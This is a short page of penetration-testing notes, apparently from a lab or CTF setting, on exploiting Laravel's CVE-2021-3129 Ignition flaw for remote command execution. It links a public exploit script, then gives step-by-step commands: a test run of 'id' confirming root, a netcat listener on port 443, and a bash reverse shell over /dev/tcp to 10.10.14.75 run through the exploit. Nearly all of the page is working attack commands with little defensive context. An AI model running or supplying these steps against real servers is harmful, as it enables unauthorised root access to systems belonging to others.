---
description: >-
  Laravel exploitation notes for CVE-2021-3129 RCE, PHP Ignition command execution, id validation, Netcat listener setup, and root reverse shell access.
icon: laravel
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Laravel

## Exploiting Laravel CMS (CVE-2021-3129)

{% embed url="https://github.com/0x0d3ad/CVE-2021-3129" %}

<figure><img src="../.gitbook/assets/image (678).png" alt=""><figcaption></figcaption></figure>

#### Arbitrary command execution

Exploit CVE-2021-3129 to execute arbitrary commands on the server. First, test command execution with `id`:

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'id'
```

The output confirms root privileges.

<figure><img src="../.gitbook/assets/{55509709-B678-488F-B911-350B40351CAE}.png" alt=""><figcaption></figcaption></figure>

### Getting an interactive reverse shell

To get an interactive shell, start a listener on port 443:

```bash
nc -nvlp 443
```

Then run a reverse shell on the target through the exploit:

{% code overflow="wrap" %}
```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'bash -c "bash -i >&/dev/tcp/10.10.14.75/443 0>&1"'
```
{% endcode %}

This provides root access on the target.

<figure><img src="../.gitbook/assets/{7D8A6B14-4811-4503-AB7E-6CCAA2692F23}.png" alt=""><figcaption></figcaption></figure>
